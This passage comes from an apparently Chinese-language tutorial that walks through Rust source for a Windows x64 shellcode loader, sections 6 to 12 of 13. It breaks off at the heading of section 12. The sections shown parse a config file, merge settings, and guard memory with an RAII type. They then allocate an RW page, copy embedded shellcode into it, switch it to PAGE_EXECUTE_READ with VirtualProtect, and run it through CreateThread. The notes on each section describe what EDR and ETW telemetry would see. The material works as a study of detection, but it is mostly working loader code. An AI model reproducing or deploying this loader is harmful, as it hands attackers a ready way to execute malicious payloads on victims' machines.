本段用第三个 `impl<'a> JsonParser<'a>` 块提供顶层 `parse`（强制顶层为 `{` 对象、消费完全部输入），再实现 `io_err_to_card` 把文件 I/O 错误映射为 D02 退出码（权限拒绝归 4/`E_PERM`，其他非常见 I/O 失败归 2/`E_INTERNAL`），以及 `load_json_file`：按 1 MiB 上限、拒绝目录（默认路径目录按缺失跳过）、拒绝 BOM、UTF-8 校验、空文件拒绝的顺序读取并解析配置，返回 `(JsonFields, loaded)`。

```rust
// src/main.rs 第 6/13 段：JSON 解析器（下）：顶层 parse、字段提取与配置文件读取门禁
impl<'a> JsonParser<'a> {
    /// parse：要求顶层必须是 JSON 对象，且在跳空白后游标精确抵达输入末尾（拒绝尾随内容）。
    fn parse(&mut self) -> Result<(), ()> {
        self.ws();
        if self.pos >= self.src.len() || self.src[self.pos] != b'{' { return Err(()); }
        self.value(true)?; // top=true 才会写入 log_level/shellcode_bin 与 unknown_keys
        self.ws();
        if self.pos != self.src.len() { return Err(()); } // 拒绝 "{...} {...}" 或尾随逗号垃圾
        Ok(())
    }
}
/// io_err_to_card：把 std::io::Error 分类为 D02 退出码；PermissionDenied -> E_PERM(4)，其余 -> E_INTERNAL(2)。
/// detail 只写固定 context 与 io 错误类别 Debug 名，不拼接本机绝对路径，避免日志泄露目录结构。
fn io_err_to_card(context: &str, e: &std::io::Error) -> CardError {
    if e.kind() == std::io::ErrorKind::PermissionDenied {
        CardError::new(4, "E_PERM", format!("{context} denied (PermissionDenied)"))
    } else {
        CardError::new(2, "E_INTERNAL", format!("{context} io failure ({:?})", e.kind()))
    }
}
/// parse_json_into：跑完整语法与尾随校验；语法错误归 E_JSON(3)，已知字段类型不符归 E_VERIFY(3)。
/// 两者都退出码 3，但短码不同，便于防守方在日志中区分「文件不是合法 JSON」与「字段值类型写错」。
fn parse_json_into(text: &str) -> Result<JsonFields, CardError> {
    let mut p = JsonParser::new(text);
    p.parse().map_err(|_| CardError::new(3, "E_JSON", "invalid JSON syntax, duplicate key or depth > 64"))?;
    if let Some(field) = &p.type_error {
        // field 只可能是 "log_level" 或 "shellcode_bin" 两个内部常量字段名，不含用户输入值
        return Err(CardError::new(3, "E_VERIFY", format!("JSON field {field} must be a string")));
    }
    // 解构拆出所需字段所有权，其余解析器临时字段随之释放
    let JsonParser { log_level, shellcode_bin, unknown_keys, .. } = p;
    Ok(JsonFields { log_level, shellcode_bin, unknown_keys })
}
/// load_json_file：读取并校验配置文件；返回 (字段, 是否加载了 JSON)。
/// 默认路径不存在或指向目录返回 (default, false) 跳过文件层；显式路径不存在或目录返回 E_ARG(1)。
/// 文件超 1 MiB、BOM、非 UTF-8、空白文件返回 E_JSON(3)；读取权限被拒返回 E_PERM(4)。
fn load_json_file(path: &str, explicit: bool) -> Result<(JsonFields, bool), CardError> {
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(e) => {
            if e.kind() == std::io::ErrorKind::NotFound {
                if explicit { return Err(CardError::new(1, "E_ARG", "explicit config file not found")); }
                return Ok((JsonFields::default(), false)); // 默认配置缺失按 D02 允许跳过文件层
            }
            return Err(io_err_to_card("config stat", &e));
        }
    };
    if meta.is_dir() {
        // Windows 上 fs::read 目录会报 PermissionDenied/AccessDenied；提前区分避免默认配置被误判为 E_PERM(4)
        if explicit { return Err(CardError::new(1, "E_ARG", "explicit config path is a directory")); }
        return Ok((JsonFields::default(), false));
    }
    if meta.len() > MAX_CONFIG_BYTES { return Err(CardError::new(3, "E_JSON", "config file exceeds 1 MiB")); }
    let raw = std::fs::read(path).map_err(|e| io_err_to_card("config read", &e))?;
    // metadata 之后文件可能被并发改写增大，读入后再复核一次长度
    if raw.len() > MAX_CONFIG_BYTES as usize { return Err(CardError::new(3, "E_JSON", "config file exceeds 1 MiB")); }
    // D02 明确拒绝 UTF-8 BOM（EF BB BF），部分编辑器默认带 BOM 写出，这里提前给出明确错误
    if raw.starts_with(&[0xEF, 0xBB, 0xBF]) { return Err(CardError::new(3, "E_JSON", "UTF-8 BOM is not allowed")); }
    let text = std::str::from_utf8(&raw).map_err(|_| CardError::new(3, "E_JSON", "config is not valid UTF-8"))?;
    if text.trim().is_empty() { return Err(CardError::new(3, "E_JSON", "config file is empty or whitespace only")); }
    Ok((parse_json_into(text)?, true))
}
```
条件：见卡头前提；只读打开 `<CONFIG_FILE>` 指定路径（相对路径基于进程当前工作目录），不修改配置文件；默认配置文件缺失不视为错误。
检测/噪声：配置文件读取在主机文件审计或 EDR 上可见普通文件 `ReadFile` 行为；解析失败时向 `stderr` 写一条 `fatal`（`E_JSON`/`E_VERIFY` rc=3，或 `E_PERM` rc=4、`E_ARG` rc=1）后退出，不创建可执行内存页。

### 7. 四层配置合并、`<SHELLCODE_BIN>` 嵌入一致性校验与日志阈值生效

本段完成 D02 第 3.2 节的四层合并与最终校验：配置文件入口按 `--config` > `CSKF_CONFIG` > 默认路径解析并判断 `explicit`；`first_str`（纯函数，便于单测）按命令行 > 环境变量 > JSON > 默认常量取值；校验 `log_level` 枚举、`shellcode_bin` 路径字符与无 `..` 段，并核对归一化后的 `shellcode_bin` 与 `EMBEDDED_REL_PATH`（即 `include_bytes!` 实际嵌入的相对路径）一致，不一致退出 3（`E_VERIFY`）防止误以为运行期能换嵌入载荷。

```rust
// src/main.rs 第 7/13 段：四层配置合并、<SHELLCODE_BIN> 嵌入一致性校验与日志阈值生效
/// env_nonempty：读取环境变量；未设置、非 Unicode 或空字符串一律视为未设置（D02 缺省不覆盖）。
fn env_nonempty(key: &str) -> Option<String> {
    std::env::var(key).ok().filter(|v| !v.is_empty())
}
/// first_str：纯函数实现四层优先级取值；cli > env > json > default。独立成纯函数便于无环境副作用单测。
fn first_str(cli: Option<&String>, env: Option<String>, json: Option<&String>, default: &str) -> String {
    if let Some(v) = cli { return v.clone(); } // 命令行层最高优先
    if let Some(v) = env { return v; } // 其次非空环境变量（env 已转所有权 String）
    if let Some(v) = json { return v.clone(); } // 再次 JSON 字段（类型已在 parse_json_into 校验为字符串）
    default.to_string() // 最后回退编译期默认宏对应的常量
}
/// normalize_rel_path：把反斜杠统一为正斜杠、去掉前导 ./ 并转 ASCII 小写，用于 Windows 路径标签等价比较。
/// 注意只用于标签比较，不把运行期字符串拿去打开文件执行。
fn normalize_rel_path(p: &str) -> String {
    let mut s = p.replace('\\', "/");
    while let Some(rest) = s.strip_prefix("./") { s = rest.to_string(); } // ././payload 等前缀一并去掉
    s.to_ascii_lowercase()
}
/// load_config：组装最终 Config 并设置全局日志阈值。所有校验失败在分配可执行内存前返回。
/// 失败分支：路径/枚举/范围错误 E_ARG(1)；文件 I/O 拒绝 E_PERM(4) 或 E_INTERNAL(2)；
/// JSON/类型错误 E_JSON(3)/E_VERIFY(3)；嵌入路径不一致 E_VERIFY(3)。
fn load_config(cli: &CliOptions) -> Result<Config, CardError> {
    // CSKF_CONFIG 非空同样视为显式指定配置，文件缺失时按 E_ARG(1) 拒绝
    let env_cfg = env_nonempty("CSKF_CONFIG");
    let explicit = cli.explicit_config || env_cfg.is_some();
    let path = cli.config_path.clone().or_else(|| env_cfg)
        .unwrap_or_else(|| DEFAULT_CONFIG_PATH.to_string());
    check_short_text(&path, "config path")?; // 复用 ≤260 字符与无 NUL 校验
    let (fields, loaded) = load_json_file(&path, explicit)?;
    // 合并 log_level：CLI --log-level > CSKF_LOG_LEVEL > JSON log_level > DEFAULT_LOG_LEVEL
    let log_level = first_str(cli.log_level.as_ref(), env_nonempty("CSKF_LOG_LEVEL"),
                              fields.log_level.as_ref(), DEFAULT_LOG_LEVEL);
    let lvl_num = log_level_num(&log_level)
        .ok_or_else(|| CardError::new(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR"))?;
    // 合并 shellcode_bin：默认标签取 EMBEDDED_REL_PATH（对应 <SHELLCODE_BIN> 默认 ./payload/shellcode.bin）
    let shellcode_bin = first_str(cli.shellcode_bin.as_ref(), env_nonempty("CSKF_SHELLCODE_BIN"),
                                  fields.shellcode_bin.as_ref(), EMBEDDED_REL_PATH);
    check_short_text(&shellcode_bin, "shellcode_bin")?;
    if shellcode_bin.replace('\\', "/").split('/').any(|seg| seg == "..") {
        // 拒绝 .. 段，防止标签指向项目外路径造成误解
        return Err(CardError::new(1, "E_ARG", "shellcode_bin must not contain .. path segments"));
    }
    // 关键语义守卫：include_bytes! 的字节在编译期已固定，运行期配置只能做一致性断言，不能换载荷
    if normalize_rel_path(&shellcode_bin) != normalize_rel_path(EMBEDDED_REL_PATH) {
        return Err(CardError::new(3, "E_VERIFY",
            "runtime shellcode_bin differs from include_bytes! embedded path; edit source literal and rebuild"));
    }
    // 全部校验通过后才更新日志阈值；在此之前日志按默认 INFO 或调用方默认值过滤
    LOG_THRESHOLD.store(lvl_num, Ordering::Relaxed);
    if !loaded {
        emit_log(2, "WARN", "config.default_missing", 0, "default config missing; defaults used", None, None, None);
    }
    if fields.unknown_keys > 0 {
        // 按 D02 只记一次 WARN 且不打印字段值；为更稳妥也不打印键名，仅给出个数
        emit_log(2, "WARN", "config.unknown_fields", 0,
                 &format!("ignored unknown top-level JSON fields: count={}", fields.unknown_keys), None, None, None);
    }
    let wait_label = if cli.wait_ms == 0 { "INFINITE".to_string() } else { cli.wait_ms.to_string() };
    // 只记相对标签、级别、等待模式与 json_loaded 布尔值，不含绝对路径或文件内容
    emit_log(1, "INFO", "config.loaded", 0,
             &format!("config loaded: log_level={} wait_ms={} json_loaded={} sc_label={}",
                      log_level, wait_label, loaded, normalize_rel_path(&shellcode_bin)),
             None, None, None);
    Ok(Config { log_level, shellcode_bin, wait_ms: cli.wait_ms })
}
```
条件：见卡头前提；运行期 `shellcode_bin` 归一化后必须等于 `payload/shellcode.bin`（或默认 `EMBEDDED_REL_PATH` 修改后的对应值）；如需嵌入其他 `<SHELLCODE_BIN>` 路径的载荷，先改第 1 段 `include_bytes!` 字面量与 `EMBEDDED_REL_PATH` 常量并重新 `cargo build --release`。
检测/噪声：合并过程只读进程环境变量与内存 JSON，不写环境变量、不写注册表；日志阈值生效后按 `--log-level` 过滤后续输出，非法配置在 `VirtualAlloc` 之前退出，目标机上不产生私有可执行页或新线程。

### 8. Win32 错误映射、`ProtectedRegion` RAII 守卫与载荷范围校验

本段定义 Win32 错误分类（`5`/`6` → `E_PERM` 4，`87` → `E_ARG` 1，其余系统资源类失败 → `E_INTERNAL` 2；`HRESULT` 低 16 位还原 Win32 码）、嵌入载荷 1 B–16 MiB 范围校验，以及私有内存页守卫 `ProtectedRegion`。守卫的 `free_now` 在线程确认退出后执行 `VirtualFree(MEM_RELEASE)`；`detach` 用于超时或等待失败且线程可能仍在执行的分支，禁止释放代码页，随后依赖进程退出由内核统一回收；其余提前返回或异常路径由 `Drop` 兜底释放未脱离的私有页，避免失败泄漏。

```rust
// src/main.rs 第 8/13 段：Win32 错误映射、ProtectedRegion RAII 守卫与载荷范围校验
/// map_win32：把 Win32 错误码映射为 D02 退出码与短码；detail 只写十进制错误号，不拼本地化多行文本。
fn map_win32(context: &str, os_code: u32) -> CardError {
    let code = (os_code as u32) & 0xFFFF; // 防御性截断，确保是 16 位 Win32 错误码空间
    let (exit_code, short) = match code {
        5 | 6 => (4, "E_PERM"),   // ERROR_ACCESS_DENIED(5) / ERROR_INVALID_HANDLE(6) 归权限与句柄访问类
        87 => (1, "E_ARG"),       // ERROR_INVALID_PARAMETER(87) 归参数类
        _ => (2, "E_INTERNAL"),   // 8(内存不足)/1455(提交限额) 等系统资源失败归 E_INTERNAL(2)
    };
    CardError::new(exit_code, short, format!("{context} failed: Win32 error {code}"))
}
/// map_win32_err：处理 windows 0.58 返回 Result 的 API 错误；HRESULT_FROM_WIN32 的低 16 位即原始 Win32 码。
fn map_win32_err(context: &str, e: &windows::core::Error) -> CardError {
    // windows::core::Error::code() 返回 HRESULT(pub i32)，按位取低 16 位还原
    let os_code = (e.code().0 as u32) & 0xFFFF;
    map_win32(context, os_code)
}
/// validate_sc：校验嵌入字节非空且不超过 D02 16 MiB 上限；失败归 E_ARG(1)，不分配内存。
fn validate_sc(sc: &[u8]) -> Result<(), CardError> {
    if sc.is_empty() { return Err(CardError::new(1, "E_ARG", "embedded shellcode is empty (0 bytes)")); }
    if sc.len() > MAX_SC_BYTES {
        return Err(CardError::new(1, "E_ARG", "embedded shellcode exceeds 16 MiB limit"));
    }
    Ok(())
}
/// ProtectedRegion 记录 VirtualAlloc 得到的私有页基址、申请字节数与脱离标志。
/// 所有字段均为 Rust 本地数值，不写入共享内存；ptr 仅在本卡当前进程内有效。
struct ProtectedRegion {
    ptr: *mut c_void,
    size: usize,
    detached: bool,
}
impl ProtectedRegion {
    /// free_now：线程确认退出后主动 VirtualFree(MEM_RELEASE)；成功返回本次释放的申请字节数。
    /// 失败分支：VirtualFree 返回 Err 时保留 self.ptr 不变，由 Drop 再兜底尝试一次，并向上返回错误。
    fn free_now(&mut self) -> Result<usize, CardError> {
        if self.ptr.is_null() { return Ok(0); } // 已释放或从未分配，幂等返回
        let freed = self.size;
        // dwSize=0 + MEM_RELEASE 要求释放整个预留区域；RX 页无需先改回 RW 即可释放
        unsafe { VirtualFree(self.ptr, 0, MEM_RELEASE) }.map_err(|e| map_win32_err("VirtualFree", &e))?;
        self.ptr = std::ptr::null_mut(); // 清空指针防 Drop 二次释放
        self.size = 0;
        Ok(freed)
    }
    /// detach：标记放弃主动释放。仅用于载荷线程可能仍在私有页内执行的分支（超时/WAIT_FAILED），
    /// 调用方随后必须以非 0 退出码结束进程，让 OS 在销毁进程时终止线程并回收页。
    fn detach(&mut self) {
        self.detached = true;
    }
}
impl Drop for ProtectedRegion {
    /// drop：未脱离且指针非空时兜底释放。Drop 内不 panic（忽略 VirtualFree 返回值）。
    fn drop(&mut self) {
        if !self.detached && !self.ptr.is_null() {
            // RX 或 RW 页均可直接 MEM_RELEASE；即使前面 VirtualProtect 只改了一半页也照样整块释放
            unsafe { let _ = VirtualFree(self.ptr, 0, MEM_RELEASE); }
            self.ptr = std::ptr::null_mut();
            self.size = 0;
        }
    }
}
```
条件：见卡头前提；`ProtectedRegion` 只能包裹本进程 `VirtualAlloc` 以 `MEM_RELEASE` 语义分配的区域，不能拿去包裹外部传入或其他模块的地址；`free_now` 只能在确认线程不再执行目标页后调用。
检测/噪声：`VirtualFree` 会释放 `MEM_PRIVATE` 页，使后续内存扫描中的私有可执行区消失；错误映射本身为纯 CPU 逻辑，`map_win32_err` 不额外调用会覆盖 last-error 的 Win32 API。`Drop` 释放通常在错误分支与进程退出前发生，Sysmon 无直接对应事件。

### 9. `--selftest` 只读自检

本段实现 `--selftest` 分支与 FNV-1a 64 位非密码学校验辅助：复核载荷范围与编译目标架构，计算嵌入字节数、D02 允许的脱敏前 16 字节 hex 前缀与整体 64 位 FNV-1a 一致性标签（仅用于本地核对嵌入切片未算错，不作密码学完整性证明），向 `stdout` 输出一行机器可读 JSON（明确 `alloc_executed:false`、`thread_created:false`）并写 `selftest.begin`/`selftest.ok` 日志后返回 `Ok`。全程不调用任何 Win32 内存或线程函数，适合在教学验收前先验证配置、标签一致性和嵌入文件是否就是预期的那份测试桩。

```rust
// src/main.rs 第 9/13 段：--selftest 只读自检与嵌入摘要核对
/// fnv1a64：标准 FNV-1a 64 位非密码学哈希（offset basis 0xcbf29ce484222325，prime 0x100000001b3）。
/// 输入任意字节切片，返回 u64 标签；无失败分支。仅用于 --selftest 本地核对嵌入内容一致性，防篡改证明须另用 SHA-256。
fn fnv1a64(data: &[u8]) -> u64 {
    // wrapping_mul 显式按 u64 模 2^64 回绕乘法，避免 debug 构建整数溢出 panic
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in data {
        h ^= *b as u64; // 先异或当前字节（FNV-1a 与 FNV-1 的顺序差异就在此处）
        h = h.wrapping_mul(0x100_0000_01b3); // 再乘 FNV 64 素数并取低 64 位
    }
    h
}
/// run_selftest：只读自检；输入为已合并配置 conf 与编译期嵌入切片 sc，成功返回 Ok(())，失败返回 CardError。
/// 失败分支：载荷为空/超 16 MiB（E_ARG 1）；非 x86_64 编译目标（E_VERIFY 3）。绝不调用 VirtualAlloc/CreateThread。
fn run_selftest(conf: &Config, sc: &[u8]) -> Result<(), CardError> {
    let t0 = Instant::now();
    // 先记 begin 事件；此时日志级别已是 load_config 合并后的阈值
    emit_log(1, "INFO", "selftest.begin", 0, "selftest begin: read-only config and embedded byte check",
             None, Some(sc.len()), None);
    validate_sc(sc)?; // 只做内存切片长度校验，不读外部 shellcode 文件
    if !cfg!(all(windows, target_arch = "x86_64")) {
        // 兜底编译架构检查（正常 MSVC x64 构建恒为 true），不满足按 E_VERIFY(3) 拒绝
        return Err(CardError::new(3, "E_VERIFY", "selftest requires x86_64 windows build"));
    }
    let n = sc.len(); // 嵌入切片精确长度；与磁盘文件比对可由调用方用 (Get-Item ...).Length 核对
    let head = hex_prefix(sc, 16); // D02 4.3 允许的前 16 字节十六进制，不输出完整载荷 hex
    let tag = fnv1a64(sc); // 整段嵌入字节的 64 位一致性标签，固定 16 位小写十六进制输出
    let dur = t0.elapsed().as_millis(); // 记录只读核对耗时（非负整数毫秒）
    // stdout 输出单行合法 JSON；布尔值小写 true/false，字段名固定，方便 jq 或脚本断言
    println!(
        "{{\"mode\":\"selftest\",\"embedded_bytes\":{},\"head16_hex\":\"{}\",\"fnv1a64\":\"{:016x}\",\"log_level\":\"{}\",\"wait_ms\":{},\"sc_label\":\"{}\",\"alloc_executed\":false,\"thread_created\":false}}",
        n, head, tag, json_escape(&conf.log_level), conf.wait_ms, json_escape(&normalize_rel_path(&conf.shellcode_bin))
    );
    // selftest.ok 作为最后一条 stderr 日志；bytes 记录嵌入字节数
    emit_log(1, "INFO", "selftest.ok", 0,
             "selftest ok: config and embedded bytes verified; no alloc or thread created",
             None, Some(n), Some(dur));
    Ok(())
}
```
条件：见卡头前提；仍需编译期 `<SHELLCODE_BIN>` 文件已存在（因为 `include_bytes!` 在编译期嵌入）；`--selftest` 读取可选配置但不改文件、不改全局环境变量、不分配可执行页、不创建线程。
检测/噪声：只有进程启动时的 Sysmon 1 / 4688、普通配置文件读取（若有配置）以及 `stderr`/`stdout` 输出；`VirtualQuery` 快照中**不会**出现本加载器新增的私有 RW/RX 页，适合用来区分「程序启动了」与「执行链真正跑了」。

### 10. RW 分配、`copy_nonoverlapping` 复制、`VirtualProtect` RX 翻转与指令缓存刷新

本段严格按清单顺序实现内存准备阶段：`VirtualAlloc(None, sc.len(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` 得到私有 RW 页并立即构造 `ProtectedRegion` 守卫（后续任何失败自动释放）→ 立刻在判空失败分支先取 `last_os_error` 再记日志 → `std::ptr::copy_nonoverlapping` 复制嵌入字节 → `VirtualProtect(buf, sc.len(), PAGE_EXECUTE_READ, &mut old)` 翻转为 RX → `FlushInstructionCache` 刷新指令缓存（失败记 WARN 继续，理由见注释）。成功返回 `Ok(region)` 时页已是 RX，尚未创建任何线程。

```rust
// src/main.rs 第 10/13 段：RW 分配、copy_nonoverlapping 复制、VirtualProtect RX 翻转与指令缓存刷新
/// allocate_and_protect：在调用方当前进程分配 MEM_PRIVATE RW 页、复制 sc 并改为 PAGE_EXECUTE_READ。
/// 成功返回带守卫的 ProtectedRegion（页保护为 RX，尚未建线程）；失败以 CardError 返回，守卫负责释放已分配页。
fn allocate_and_protect(sc: &[u8]) -> Result<ProtectedRegion, CardError> {
    validate_sc(sc)?; // 进入 Win32 前再次确认 1 B..16 MiB 范围，sc.len() 非零保证分配长度合法
    let size = sc.len(); // 分配与改保护均用精确字节数，系统内部按页粒度向上对齐
    // 清单调用：首参 None 由系统选基址；MEM_COMMIT|MEM_RESERVE 一次预留并提交；PAGE_READWRITE 初始不可执行
    let buf: *mut c_void = unsafe { VirtualAlloc(None, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) };
    if buf.is_null() {
        // VirtualAlloc 失败只返回 NULL；必须在写任何日志/格式化之前立刻取 last_os_error 防错误码被覆盖
        let os_code = std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32;
        return Err(map_win32("VirtualAlloc", os_code));
    }
    // 拿到非空指针立刻交给 RAII 守卫；此后所有 ? 提前返回都会自动 VirtualFree，不会泄漏私有内存
    let t0 = Instant::now();
    let region = ProtectedRegion { ptr: buf, size, detached: false };
    emit_log(1, "INFO", "mem.alloc.rw", 0, "VirtualAlloc MEM_COMMIT|MEM_RESERVE PAGE_READWRITE ok",
             None, Some(size), None);
    // unsafe 契约：sc.as_ptr() 指向 &'static 嵌入切片前 size 字节可读；buf 非空且为新分配可写私有页、
    // 长度 >= size；源在 EXE .rdata（MEM_IMAGE），目的为新 MEM_PRIVATE 分配，两段绝不重叠，u8 对齐为 1。
    unsafe { std::ptr::copy_nonoverlapping(sc.as_ptr(), buf as *const u8 as *mut u8, sc.len()) };
    // DEBUG 级记录复制完成；不含目标地址与字节内容
    emit_log(0, "DEBUG", "mem.copy", 0, "copy_nonoverlapping completed into RW region", None, Some(size), None);
    // old 为可写 PAGE_PROTECTION_FLAGS 变量，接收 VirtualProtect 写回的旧保护值（预期 0x04 PAGE_READWRITE）
    let mut old: PAGE_PROTECTION_FLAGS = PAGE_PROTECTION_FLAGS(0);
    // 清单调用：把整段页改为 PAGE_EXECUTE_READ（RX，不可写），不带 WRITE 权限
    unsafe { VirtualProtect(buf, sc.len(), PAGE_EXECUTE_READ, &mut old) }
        .map_err(|e| map_win32_err("VirtualProtect", &e))?;
    // 若 VirtualProtect 失败，上面 ? 返回时 region Drop 释放该私有页，不进入后续建线程步骤
    emit_log(1, "INFO", "mem.protect.rx", 0, "VirtualProtect PAGE_EXECUTE_READ ok",
             None, Some(size), Some(t0.elapsed().as_millis()));
    // 写入代码后刷新指令缓存是 Win32 契约；x64 通常缓存一致，失败仅记 WARN 不中断主链
    if let Err(e) = unsafe { FlushInstructionCache(GetCurrentProcess(), buf, size) } {
        // GetCurrentProcess() 是伪句柄，只作本调用入参，绝不能 CloseHandle
        let ce = map_win32_err("FlushInstructionCache", &e).to_string();
        emit_log(2, "WARN", "mem.icache.warn", 2, "FlushInstructionCache reported error; continuing on x64",
                 Some(&ce), None, None);
    }
    Ok(region)
}
```
条件：见卡头前提；当前进程对自有地址空间执行 `VirtualAlloc`/`VirtualProtect` 无需跨进程权限，普通用户权限即可；若受安全软件内存保护策略拦截（如返回 `ERROR_ACCESS_DENIED`）按 `E_PERM`（4）失败退出，`Drop` 尝试回收已分配页。
检测/噪声：`VirtualAlloc`（底层 `NtAllocateVirtualMemory`）创建 `Type=MEM_PRIVATE`（`0x20000`）、`State=MEM_COMMIT`（`0x1000`）、初始 `PAGE_READWRITE`（`0x04`）的区域；`VirtualProtect`（底层 `NtProtectVirtualMemory`）把同一区域保护从 `0x04` 翻转为 `0x20`（`PAGE_EXECUTE_READ`）。Sysmon 无对应通用事件，ETW-TI/EDR 内存回调可记录分配与保护翻转；`mem.alloc.rw`→`mem.protect.rx` 之间是 RW 写入窗口。

### 11. `transmute` 函数指针、`CreateThread`、等待、`CloseHandle`、释放与异常分支

本段执行清单后半链：把 RX 页首址 `buf` 重解释为 `extern "system" fn() -> u32`（清单原句），再重解释为与 `LPTHREAD_START_ROUTINE` 元素匹配的 `unsafe extern "system" fn(*mut c_void) -> u32` 包成 `Some` 传给 `CreateThread(None, 0, start, None, THREAD_CREATION_FLAGS(0), None)`；随后按默认 `INFINITE`（`--wait-ms 0`）或非 0 毫秒调用 `WaitForSingleObject`，对 `WAIT_OBJECT_0`（正常退出→读退出码→`CloseHandle`→`VirtualFree`）、`WAIT_TIMEOUT` 与 `WAIT_FAILED`（关闭句柄、`detach` 保留执行页、返回错误退出码由 OS 回收）做严格区分。

```rust
// src/main.rs 第 11/13 段：transmute 函数指针、CreateThread、等待、CloseHandle 与释放
/// execute_and_wait：在已改为 RX 的 region 上建本进程线程并等待结束，再关闭句柄并释放页。
/// 输入 region 可变借用（可能 detach 或释放）与配置 conf（读取 wait_ms）；成功返回 Ok(())。
/// 失败分支：CreateThread 失败 E_PERM(4)/E_ARG(1)/E_INTERNAL(2)（region 未建线程，由 Drop 安全释放）；
/// WAIT_TIMEOUT 返回 E_TIMEOUT(2)、WAIT_FAILED 按 last-error 分类，二者均 detach 后靠进程退出回收。
fn execute_and_wait(region: &mut ProtectedRegion, conf: &Config) -> Result<(), CardError> {
    let buf = region.ptr; // 已通过 VirtualProtect 确认为 PAGE_EXECUTE_READ 的非空私有页基址
    // 清单原句形态：数据指针按位转为 extern "system" fn() -> u32；x64 下两者均 8 字节，system 为 Win64 ABI
    let f: extern "system" fn() -> u32 = unsafe { std::mem::transmute(buf) };
    // windows 0.58 的 LPTHREAD_START_ROUTINE 实参签名为 *mut c_void 且 unsafe；
    // 函数指针间重解释后包 Some 供 CreateThread 使用；线程参数为 None(NULL)，RCX 值被 0 形参函数忽略
    let f_abi: unsafe extern "system" fn(*mut c_void) -> u32 = unsafe { std::mem::transmute(f) };
    let start: LPTHREAD_START_ROUTINE = Some(f_abi);
    // 清单调用参数逐项对应：None 默认安全属性（句柄不继承）、0 默认栈、start 入口、None 无线程参数、
    // THREAD_CREATION_FLAGS(0) 立即运行、None 不返回 TID；返回 windows 0.58 的 Result<HANDLE>
    let h: HANDLE = unsafe { CreateThread(None, 0, start, None, THREAD_CREATION_FLAGS(0), None) }
        .map_err(|e| map_win32_err("CreateThread", &e))?;
    // 走到这里说明本进程内新线程已创建并可能立即开始执行；不打印句柄数值与入口绝对地址
    emit_log(1, "INFO", "thread.create", 0, "CreateThread ok: local process thread started at RX entry",
             None, None, None);
    // conf.wait_ms 默认 0 -> INFINITE(0xFFFFFFFF)，即清单 WaitForSingleObject(h, INFINITE)
    let timeout_ms: u32 = if conf.wait_ms == 0 { INFINITE } else { conf.wait_ms };
    let t0 = Instant::now();
    let wr = unsafe { WaitForSingleObject(h, timeout_ms) }; // 本进程内等待，非可警告等待，不触发 APC 投递
    if wr.0 == WAIT_OBJECT_0.0 {
        // 分支一：线程对象已 signaled（线程已结束），此时读取/关闭/释放执行页都安全
        let mut exit_code: u32 = 0;
        let got_code = unsafe { GetExitCodeThread(h, &mut exit_code) }.is_ok();
        let desc = if got_code { exit_code.to_string() } else { "unknown".to_string() };
        emit_log(1, "INFO", "thread.exited", 0,
                 &format!("WaitForSingleObject WAIT_OBJECT_0; thread exit_code={desc}"),
                 None, None, Some(t0.elapsed().as_millis()));
        // 先 CloseHandle 关闭线程句柄，再 VirtualFree 释放代码页；关闭句柄不销毁已退出的页内容
        match unsafe { CloseHandle(h) } {
            Ok(()) => emit_log(1, "INFO", "handle.closed", 0, "CloseHandle on thread handle ok", None, None, None),
            Err(e) => {
                // 线程已退出，关句柄失败只泄漏到进程退出（马上退出由 OS 回收），不阻止释放执行页
                let ce = map_win32_err("CloseHandle", &e).to_string();
                emit_log(2, "WARN", "handle.close_failed", 4, "CloseHandle failed after thread exit",
                         Some(&ce), None, None);
            }
        }
        let freed = region.free_now()?; // VirtualFree(MEM_RELEASE)，成功清零内部 ptr 防二次释放
        emit_log(1, "INFO", "mem.freed", 0, "VirtualFree MEM_RELEASE ok after thread exit",
                 None, Some(freed), None);
        return Ok(()); // 主流程成功退出码 0；载荷自身 exit_code 非 0 只体现在上面 msg 中
    }
    if wr.0 == WAIT_TIMEOUT.0 {
        // 分支二：超时，线程极可能仍在私有 RX 页里执行。CloseHandle 只减句柄计数不杀线程
        let _ = unsafe { CloseHandle(h) };
        region.detach(); // 关键：不 VirtualFree，避免仍在取指执行的线程 use-after-free 崩溃
        emit_log(2, "WARN", "thread.timeout", 2,
                 "WaitForSingleObject timed out; handle closed, region left for process exit",
                 None, None, Some(t0.elapsed().as_millis()));
        return Err(CardError::new(2, "E_TIMEOUT",
            format!("thread wait timed out after {timeout_ms} ms; exiting process to reclaim")));
    }
    // 分支三：WAIT_FAILED 或未预期状态。先取 last_os_error 再 CloseHandle，防止 last-error 被覆盖
    let last_err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0) as u32;
    let _ = unsafe { CloseHandle(h) };
    region.detach(); // 线程状态不确定，同样不释放可能正在执行的页
    if wr.0 == WAIT_FAILED.0 {
        return Err(map_win32("WaitForSingleObject WAIT_FAILED", last_err));
    }
    Err(CardError::new(2, "E_INTERNAL",
        format!("unexpected WaitForSingleObject status 0x{:x}", wr.0)))
}
```
条件：见卡头前提；`region.ptr` 必须保持指向有效的 RX 私有页（由 `allocate_and_protect` 保证）；`--wait-ms 0` 默认无限等待，只有自备载荷线程自行退出或返回时主线程才继续往下走。
检测/噪声：产生**本进程内**新线程（`CreateThread`）：通常**不产生** Sysmon 8（非跨进程远程线程），ETW 内核进程/线程事件或 ETW-TI 线程创建事件可见线程入口地址落在非模块 backing 的私有 RX 区；`WAIT_OBJECT_0` 后紧跟 `CloseHandle` 与 `VirtualFree`，自旋桩（`EB FE`）则长期停留在 `WaitForSingleObject` 阻塞状态、RX 私有页一直存在。

### 12. `run` 编排与 `main` 退出码兜底

本段把前面各职责函数串成整卡流程：`run_with_args` 接收参数迭代器完成 `parse_args` → `--help` 早退（退出 0 且无日志）→ `load_config`（四层合并与一致性断言）→ 取 `EMBEDDED_SC` 并 `validate_sc` → `--selftest` 分支或正式执行链（`allocate_and_protect` + `execute_and_wait`）；`run` 只是从 `std::env::args().skip(1)` 取真实参数并委托给 `run_with_args`，便于单元测试用内存迭代器验证 `--help` 分支。`main` 统一捕获 `Result`，出错时向 `stderr` 写一条 `fatal` JSONL（`err` 字段为 `"E_XXX: detail"`），再用 `std::process::exit(e.code)` 返回对应 D02 退出码。

```rust
// src/main.rs 第 12/13 段：run_with_args/run 编排与 main 退出码兜底
